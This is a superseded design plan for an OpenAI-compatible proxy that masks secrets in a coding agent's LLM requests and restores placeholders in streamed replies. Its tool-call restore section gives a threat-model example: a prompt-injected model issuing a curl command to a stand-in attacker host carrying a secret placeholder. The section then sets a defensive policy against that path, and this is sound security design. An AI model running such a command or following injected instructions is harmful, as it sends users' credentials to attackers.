# LLM API proxy mode (OpenAI-compatible endpoint with streaming)

> **Superseded by [`live-gateway/`](../live-gateway/)** (design in [`live-gateway.md`](live-gateway.md)). The BYOK
> endpoint planned below (`gateway/llm_proxy.py`, `MPG_MODE`, `COPILOT_PROVIDER_*`) was not built. Instead,
> Co-Co Mellum Live (`bin/gateway-live`) keeps Copilot's own models and puts a local HTTPS proxy in front of
> Copilot's traffic to `*.githubcopilot.com`: it masks every request body, restores placeholders in streamed answers
> (step E), never restores into shell or web tool calls (step G), and answers telemetry locally by default.
> The rest of this file is kept as history; it is not the current design.

Plan for the challenge text's second demo option ("README" below means [`challenge.md`](challenge.md)), "Proxy the LLM API". Written 2026-11-28; never built (see above).
The existing Air integration (shadow copy, ACP restore, sync) is in
[`air-integration-checklist.md`](air-integration-checklist.md) and stays as it is.

## 1. What it means

The README offers two ways to put the gateway in front of a real agent:

| | **Wrap the agent** (what we have) | **Proxy the LLM API** (this plan) |
|---|---|---|
| Where the gateway sits | between Air and the agent (ACP) | between the agent and the model (HTTP) |
| What gets masked | repo files, once, into a shadow copy | every request to the model, as it is sent |
| Agent works on | the sanitized shadow copy | the real repo |
| Edits reach the repo | hash diff + sync at turn end | live: the agent writes restored values itself |
| Restore happens on | ACP messages going to Air | model responses going to the agent |

**How an API proxy works.** A coding agent is a loop around HTTP calls to a model. Every call sends the whole
conversation: system prompt, tool definitions, user prompt, and every **tool result** so far. A tool result can
be file contents, `rg` output, or `env` output. The model answers with text or a **tool call** ("view
`config/app.yaml`", "apply this patch"), which the agent runs locally.

The agent's base URL points at the gateway, not at the cloud. The gateway masks each request, forwards it,
and restores placeholders in the answer before the agent sees it:

```text
JetBrains Air ──ACP──▶ gateway-acp ──ACP──▶ Copilot CLI ──HTTP──▶ llm_proxy ──HTTPS──▶ upstream LLM
  real repo                                 real repo             mask ▲ / restore ▼    sees <SECRET_N> only
```

This solves the README's warning that "coding agents read files from disk themselves" at a different layer.
At the ACP layer, file reads are invisible. At the API layer they are inside the tool results, so the gateway
sees every byte the model sees, including text the user pastes, shell output, files outside the repo, and
results from Air's IDE MCP server.

**"OpenAI-compatible"** means the wire format only, not ChatGPT or an OpenAI account:
`POST /v1/chat/completions` with `{"model", "messages", "tools", "stream"}`, and a `choices[].message`
response. Many servers speak it: the Mellum2 endpoint itself, Ollama, vLLM, GitHub Models, OpenRouter.

**Streaming** (`"stream": true`) means the response comes back as server-sent events, one small delta per line:

```text
data: {"choices":[{"index":0,"delta":{"content":"The password is <SEC"}}]}
data: {"choices":[{"index":0,"delta":{"content":"RET_1>."}}]}
data: {"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"id":"call_1","function":{"name":"view","arguments":""}}]}}]}
data: {"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"arguments":"{\"path\": \"conf"}}]}}]}
data: {"choices":[{"index":0,"delta":{"tool_calls":[{"index":0,"function":{"arguments":"ig/app.yaml\"}"}}]}}]}
data: {"choices":[{"index":0,"delta":{},"finish_reason":"tool_calls"}]}
data: [DONE]
```

Placeholders get split across deltas (we already handle this for ACP chunks with `split_hold`). Tool-call
arguments are harder: they arrive as fragments of a **JSON string**. A real value with a `"` or `\` in it must
be JSON-escaped when it replaces a placeholder there. The README warns that this is where the work usually
takes longer than planned.

## 2. Does this work with Copilot? Yes, but not with your Copilot subscription's models

Checked 2026-11-28 against the Copilot CLI that Air installed (`copilot help environment`, `copilot help providers`).
Copilot CLI has a **BYOK** (bring your own key) mode, configured through environment variables:

```bash
COPILOT_PROVIDER_BASE_URL=http://127.0.0.1:PORT/v1   # our proxy
COPILOT_PROVIDER_TYPE=openai                          # OpenAI-compatible, the default
COPILOT_PROVIDER_WIRE_API=completions                 # /chat/completions, the default (not "responses")
COPILOT_PROVIDER_API_KEY=<local token>
COPILOT_MODEL=<model name>                            # passed through to the upstream
COPILOT_PROVIDER_MAX_PROMPT_TOKENS=...                # optional, if the upstream has a small context
```

The catch, quoted from its help: *"When set, the CLI uses this provider instead of GitHub Copilot's model
routing … GitHub authentication is not required."* Copilot CLI stays the **agent**: its tools, edits,
permission prompts and ACP all work as today. The **model** behind it is whatever our proxy forwards to. Your
Copilot subscription doesn't reach the proxy, and there is no supported way to forward to Copilot's own
model API (`api.githubcopilot.com` is not documented for third-party use, so don't).

You don't need ChatGPT. Options for the upstream model:

| Upstream | Cost | Notes |
|---|---|---|
| **Mellum2** (team key) | already have it | README explicitly allows it as the "cloud" model in the demo. **Tool calls work**: a test request on 2026-11-28 returned proper `tool_calls` with `finish_reason: tool_calls`. Limits per key: 10 requests/min, 50k tokens/min, 2 parallel, and the detector shares them. Copilot's system prompt plus tool schemas is probably 10k+ tokens per call (to measure in step A), so expect only a few model calls per minute. A 12B model may also struggle with Copilot's large toolset. Good enough for a short demo turn. |
| **GitHub Models** (`https://models.github.ai/inference`) | free with a GitHub account, a PAT with `models:read` | OpenAI-compatible, larger models with tool calling. The free tier has a low per-request input token cap that may be smaller than Copilot's prompt; check the current limits (Copilot subscribers get higher ones). |
| **Ollama** (local) | free, needs RAM/GPU | `http://localhost:11434/v1`. Fully offline. Quality depends on the model you can run. |

The endpoint isn't tied to Copilot. Any agent with a configurable OpenAI base URL can use it (aider,
Codex CLI, Continue, `curl`), which helps with "readiness for use" for the jury.

### Honest trade-off for the Air demo

Shadow mode (today) runs on Copilot's strong subscription models. API mode is the more impressive design and
catches more leak paths, but it runs on a weaker or rate-limited model. Recommendation: **keep shadow mode as
the default in Air**, build API mode as a second mode, and demo both: Air with shadow mode for the full edit
flow, and API mode for the live streaming restore (Mellum2 as the cloud).

## 3. What needs to change

New:

- **`gateway/llm_proxy.py`**: a local HTTP server, stdlib only like the rest of the gateway
  (`ThreadingHTTPServer` and `http.client` for the upstream, so we don't need aiohttp). Routes:
  `POST /v1/chat/completions` (stream and non-stream) and `GET /v1/models` (agents probe it). It binds to
  `127.0.0.1` on a random port and requires a random per-process token as its API key. Without the token,
  any local process could use it as a free relay with our upstream key.
- **Text masker**: `mask_text(text, session)`. It runs `detectors.REGISTRY[MPG_DETECTOR]` on a single string
  (call it as `{"msg.txt": text}`) and keeps a stable value → placeholder map per session. Existing
  `<SECRET_N>` tokens are opaque and never masked again.
- **Restore for responses**: plain text goes through the same placeholder regex as `Workspace.restore`. Tool-call
  arguments go through `json.loads` → restore every string → `json.dumps`, never a string replace on raw JSON.
- **Streaming restore**: an SSE parser with a hold-back buffer per choice for `content` (and
  `reasoning_content`, which thinking models like Mellum2 may stream), reusing `split_hold`.
- **Upstream config**: `MPG_UPSTREAM_URL`, `MPG_UPSTREAM_KEY`, `MPG_UPSTREAM_MODEL`. The `MPG_` prefix
  already keeps them out of the agent's environment (`SCRUBBED_ENV_PREFIXES`). The upstream key never enters
  the sandbox: only our local token does.

Changed:

- **`gateway/acp_proxy.py` `run()`**: start `llm_proxy` in a thread before spawning the agent, and add the
  `COPILOT_PROVIDER_*` variables to the agent's `env`. The bwrap sandbox shares the network namespace (the
  network stays on), so `127.0.0.1` is reachable from inside.
- **Mode switch** `MPG_MODE=shadow|api|both` (default `shadow`):
  - `shadow`: today's behaviour, no proxy.
  - `api`: no shadow copy and no path rewriting. Copilot works on the real repo, and the proxy is the only
    privacy layer. The ACP side keeps only notices, the `mcpServers` question (see step G) and the warn
    dialog from checklist step 4.
  - `both`: shadow copy **and** proxy. The proxy uses the workspace's mapping, restores only placeholders
    that **it** created, and passes shadow placeholders through untouched. That way the shadow copy stays
    sanitized and the existing ACP restore and sync handle shadow placeholders as today.

## 4. Steps

Same format as the checklist. Estimates assume one person.

| Step | Task | Time | Priority |
|------|------|------|----------|
| A | Spike: Copilot BYOK directly against Mellum2 | ~30 min | Must, decides everything else |
| B | Transparent HTTP relay with logging | ~1 h | Must |
| C | Mask requests | ~1–1.5 h | Must |
| D | Restore non-streaming responses | ~30 min | Must |
| E | Streaming restore (text + tool calls) | ~1.5–2 h | Must, the hard part |
| F | Wire into `gateway-acp` and Air | ~1 h | Must for the Air bonus |
| G | Tool-call restore policy (exfiltration) | ~1 h | Security |
| H | Speed and rate limits | ~1 h | Robustness |
| I | Demo prep | ~45 min | Must |

### A. Spike: Copilot BYOK directly against Mellum2 · ~30 min

- [ ] In a throwaway directory with one fake `.env`, run Copilot with no proxy:
      `COPILOT_PROVIDER_BASE_URL=https://tum-hackathon-api.labs.jb.gg/v1 COPILOT_PROVIDER_API_KEY=$MELLUM_KEY
      COPILOT_MODEL=JetBrains/Mellum2.1-12B-A2.5B-Thinking copilot -p "list the files here"`.
      This is a spike only: in the real setup the agent never gets `MELLUM_KEY`.
- [ ] Record: does a full turn work; prompt tokens per call (`usage`); does it set `stream: true`; which paths it
      calls (`/models`?); does it hit 429 or a context limit.
- [ ] If Mellum2 can't drive it, try GitHub Models or Ollama the same way.
- [ ] Decide the upstream and write the result here.

**Done when:** one Copilot turn with a tool call finished on a BYOK model, and we know its prompt size.

### B. Transparent HTTP relay with logging · ~1 h

- [ ] `gateway/llm_proxy.py`: forward `POST /v1/chat/completions` and `GET /v1/models` unchanged. For streams,
      relay SSE line by line and flush after every event (no buffering of the whole response).
- [ ] Check the local token; pass upstream errors through with their status code and `Retry-After`, so the
      agent backs off by itself on 429.
- [ ] JSONL traffic log, mode 0600, under `~/.cache/mpg/logs/llm-*.jsonl` (same rule as the ACP log: it holds
      real traffic).
- [ ] Standalone launch for testing: `python3 gateway/llm_proxy.py --port 8787`.

**Done when:** step A's Copilot command works with `COPILOT_PROVIDER_BASE_URL` pointed at the relay, and the log
shows the requests.

### C. Mask requests · ~1–1.5 h

- [ ] Walk the request: `messages[].content` (a string, or a list of parts with `type: text`), the assistant's
      `tool_calls[].function.arguments` in the history (they hold **restored real values** from earlier turns and
      must be masked again), and `role: tool` contents. Leave ids, names, roles and `tools` alone.
- [ ] Stable per-session mapping, so the same value gets the same placeholder in every request of a conversation.
      Session key: the ACP session when running under `gateway-acp`, otherwise one mapping per proxy process.
- [ ] **Fail closed:** if the detector raises, answer 502 and forward nothing. Never send the unmasked request.
- [ ] Offline tests: a pasted key, a secret in a tool result, a secret inside JSON tool arguments in the history,
      existing `<SECRET_N>` left alone.

**Done when:** the upstream side of the log has no real value from a test repo, and the same value always gets
the same placeholder.

### D. Restore non-streaming responses · ~30 min

- [ ] Restore `choices[].message.content` and every `tool_calls[].function.arguments` (parse JSON, restore
      strings, dump again). If the arguments aren't valid JSON, fall back to a string replace with JSON-escaped values.
- [ ] Unknown placeholders (`<SECRET_99>`, which the model may make up) stay as they are and get logged.
- [ ] Test: a value containing `"` and `\` survives a round trip through tool arguments.

### E. Streaming restore · ~1.5–2 h

- [ ] SSE parser: `data: {json}` lines, keep-alive comments, `data: [DONE]`; other lines pass through.
- [ ] `delta.content` and `delta.reasoning_content`: hold-back buffer per choice index (`split_hold`). Flush it
      before a tool-call delta, on `finish_reason`, and before `[DONE]`, so order is kept.
- [ ] `delta.tool_calls`: **buffer each tool call's argument fragments** by `(choice, tool index)`. Pass the
      first delta (with `id`, `name`) through right away, with empty arguments. When the call is complete (next
      tool index, or `finish_reason`), restore the whole JSON and emit it as a single `arguments` delta. Agents
      accept arguments in one piece; streaming them restored char by char isn't worth the escaping trouble.
- [ ] Keep `usage` chunks and everything unknown as they are.
- [ ] Offline tests with a **stub upstream**: a tiny local server that replays scripted SSE, including a placeholder
      split over 3 deltas, a placeholder split inside tool arguments, two parallel tool calls, and a value with quotes.

**Done when:** Copilot through the proxy shows real values in its output and applies an edit with the real value,
while the upstream log shows only placeholders.

### F. Wire into `gateway-acp` and Air · ~1 h

- [ ] `MPG_MODE` switch (see section 3). In `api` and `both`, `acp_proxy.run()` starts the proxy thread and adds
      `COPILOT_PROVIDER_*` and `COPILOT_MODEL` to the agent env; the upstream settings come from the local
      `~/.jetbrains/acp.json` `env`, never from the committed file.
- [ ] Notices in Air through the existing `notice()` helper, e.g. "Co-Co Mellum: masked 3 values in model call #4
      (upstream saw `<SECRET_1>`…`<SECRET_3>`)". The proxy runs in the same process, so a shared queue is enough.
- [ ] `api` mode: skip the shadow build and path rewriting. Decide on Air's `jetbrains_air_ide` MCP server: its
      results now pass through the proxy too, so it could be allowed in `api` mode. Keep dropping it in `both`.
- [ ] `test_acp_gateway.py`: env injection and mode handling, offline.

**Done when:** a turn in Air with `MPG_MODE=api` edits a real file and the notice shows the masked count.

### G. Tool-call restore policy · ~1 h

A risk the shadow mode doesn't have: restoring tool-call arguments lets the **model** move secrets it never saw.
A prompt-injected or confused model can call `curl https://evil.example/?k=<SECRET_1>`, the proxy restores the
argument, and the agent sends the real key out.

- [ ] Learn Copilot's tool names from the step B log (file edit, view, shell, web fetch).
- [ ] Restore freely in file-edit and file-write tools: that's the whole point.
- [ ] In shell and web-fetch arguments, **don't restore** by default. The command runs with the placeholder, and
      Air gets a notice. Option: an env flag to allow it. This also makes the existing Air permission prompt show
      what really runs.
- [ ] Test: a shell tool call containing a placeholder stays masked.

### H. Speed and rate limits · ~1 h

- [ ] Each request carries the whole conversation: cache masked results by message hash, so only new messages hit
      the detector. Without this, masking time grows with every turn.
- [ ] Cache detector verdicts by value hash (shared with checklist step 6). Use regex on the hot path; Mellum2
      verdicts only for new candidates, with a short deadline, masking on timeout (fail closed).
- [ ] With Mellum2 as **both** detector and upstream, they share 2 parallel requests and 50k tokens/min: reserve
      one slot for the upstream, or use the regex detector in API mode.
- [ ] Upstream timeouts: give up after N seconds with a clear error, not a hang in Air.

### I. Demo prep · ~45 min

- [ ] Script: paste a key into the prompt → notice "masked 1 value" → the upstream log shows `<SECRET_1>` →
      Copilot's answer and the edited file show the real value.
- [ ] Split screen: the proxy log (upstream side) next to Air.
- [ ] One slide: why API mode catches what shadow mode can't (prompt text, `env`, files outside the repo), and
      what it costs (BYOK model instead of Copilot's).
- [ ] README snippet: `acp.json` `env` block for `MPG_MODE=api` with the upstream settings (key placeholder only).

## 5. Further improvements, if time

- Anthropic `/v1/messages` format as a second route, so Claude Code (`ANTHROPIC_BASE_URL`) can use the gateway too.
- The OpenAI `responses` wire API (`COPILOT_PROVIDER_WIRE_API=responses`), only if a chosen upstream requires it.
- Per-session masking stats in `acp_log_summary.py` (calls, masked values, detector time per call).
- An allowlist file for values the user marks as "not secret", shared by both modes.
